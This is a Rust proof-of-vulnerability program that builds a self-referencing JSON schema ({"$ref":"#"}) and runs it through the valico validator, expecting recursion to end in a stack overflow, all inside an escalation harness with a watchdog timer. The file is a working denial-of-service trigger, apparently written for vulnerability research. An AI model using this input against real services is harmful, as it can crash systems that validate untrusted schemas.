// PoV: valico / selfref — self-referencing schema `{"$ref":"#"}` — Ref::validate re-runs on same value, no visited set
// Amplifier: self-referencing schema `{"$ref":"#"}` — Ref::validate re-runs on same value, no visited set
// Expected terminal signal: stack overflow (StackOverflow analog).
//
//   cargo run --release --bin pov-01-selfref        # escalate

fn generate(n: u64) -> Vec<u8> {
    let _ = n;
    vec![b'x']
}

fn consume(data: &[u8]) -> Result<(), String> {
    let _ = data;
    let schema = serde_json::json!({ "$ref": "#" });
    let mut scope = valico::json_schema::Scope::new();
    let compiled = match scope.compile_and_return(schema, false) {
        Ok(c) => c,
        Err(e) => return Err(format!("{e:?}")),
    };
    let _state = compiled.validate(&serde_json::json!(1));
    Ok(())
}

// --- self-contained escalation runtime (matches the ttt2.0 PoV output protocol) ---
use std::io::Write;
use std::time::Instant;

fn bounded(msg: &str) -> String {
    let lines: Vec<&str> = msg.lines().take(40).collect();
    lines.join("\n")
}

fn escalate<G, C>(generate: G, consume: C)
where
    G: Fn(u64) -> Vec<u8>,
    C: Fn(&[u8]) -> Result<(), String>,
{
    // 60s watchdog: a background thread prints the terminal lines and exits.
    std::thread::spawn(|| {
        std::thread::sleep(std::time::Duration::from_secs(60));
        println!("timeout reached");
        let _ = std::io::stdout().flush();
        std::process::exit(3);
    });
    let mut level: u64 = 1;
    loop {
        println!("input at level {} started", level);
        let _ = std::io::stdout().flush();
        let t0 = Instant::now();
        let data = generate(level);
        let gen_us = t0.elapsed().as_micros();
        let t1 = Instant::now();
        // A recoverable Err is a benign per-level domain error (a guard): report and continue.
        // A stack overflow / allocation failure aborts the process uncaught (the real finding).
        match consume(&data) {
            Ok(()) => {
                let load_us = t1.elapsed().as_micros();
                println!(
                    "input at level {} is {} bytes, generated in {}ms and consumed in {}ms",
                    level, data.len(), gen_us, load_us
                );
            }
            Err(e) => {
                println!("--- other exception stacktrace started here --- ");
                println!("at input level {} (consumption)", level);
                println!("{}", bounded(&e));
                println!("--- other exception stacktrace ends here --- ");
            }
        }
        let _ = std::io::stdout().flush();
        level = level.saturating_mul(2);
    }
}

fn main() {
    escalate(generate, consume);
}
